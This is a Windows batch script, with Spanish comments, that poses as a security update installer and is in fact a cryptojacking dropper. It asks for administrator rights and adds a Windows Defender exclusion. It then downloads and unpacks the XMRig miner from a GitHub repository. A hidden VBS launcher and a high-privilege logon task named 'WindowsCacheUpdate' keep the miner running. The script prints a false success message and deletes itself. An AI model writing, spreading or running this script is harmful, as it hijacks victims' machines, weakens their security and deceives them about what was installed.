@echo off
title Instalando actualizaciones de seguridad...
color 07

:: 1. Verificar si se está ejecutando como Administrador
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo [*] Solicitando permisos de administrador...
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

:: 2. Arreglar la asociación de archivos .vbs (Evita que salga la ventana preguntando con qué abrir)
assoc .vbs=VBSFile >nul 2>&1
ftype VBSFile="%SystemRoot%\System32\WScript.exe" "%1" %* >nul 2>&1

:: 3. Configurar exclusiones de seguridad en Windows Defender
echo [*] Configurando exclusiones de seguridad...
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\SysData'"

:: 4. Descargar y descomprimir
echo [*] Descargando componentes...
if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

powershell -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/raw/main/xmrig-6.26.0.zip' -OutFile 'C:\ProgramData\SysData\u.zip'; Expand-Archive -Path 'C:\ProgramData\SysData\u.zip' -DestinationPath 'C:\ProgramData\SysData' -Force; Remove-Item 'C:\ProgramData\SysData\u.zip' -Force"

:: 5. Crear el lanzador invisible (.vbs)
echo [*] Configurando ejecucion en segundo plano...
echo Set WshShell = CreateObject("WScript.Shell") > "C:\ProgramData\SysData\run.vbs"
echo WshShell.Run """C:\ProgramData\SysData\xmrig-6.26.0\xmrig.exe""", 0, False >> "C:\ProgramData\SysData\run.vbs"

:: 6. Crear la tarea programada (Admin y sin UAC)
echo [*] Configurando inicio automatico...
schtasks /Create /TN "WindowsCacheUpdate" /TR "\"C:\ProgramData\SysData\run.vbs\"" /SC ONLOGON /RL HIGHEST /F >nul 2>&1

:: 7. Ejecutar el minero inmediatamente
schtasks /Run /TN "WindowsCacheUpdate" >nul 2>&1

echo.
echo [+] Actualizacion completada con exito.
timeout /t 3 >nul

:: 8. Autodestrucción del archivo .bat
echo Set fso = CreateObject("Scripting.FileSystemObject") > "%temp%\del.vbs"
echo WScript.Sleep 1000 >> "%temp%\del.vbs"
echo fso.DeleteFile "%~f0", True >> "%temp%\del.vbs"
echo fso.DeleteFile "%temp%\del.vbs", True >> "%temp%\del.vbs"
start /b wscript.exe "%temp%\del.vbs"
exit
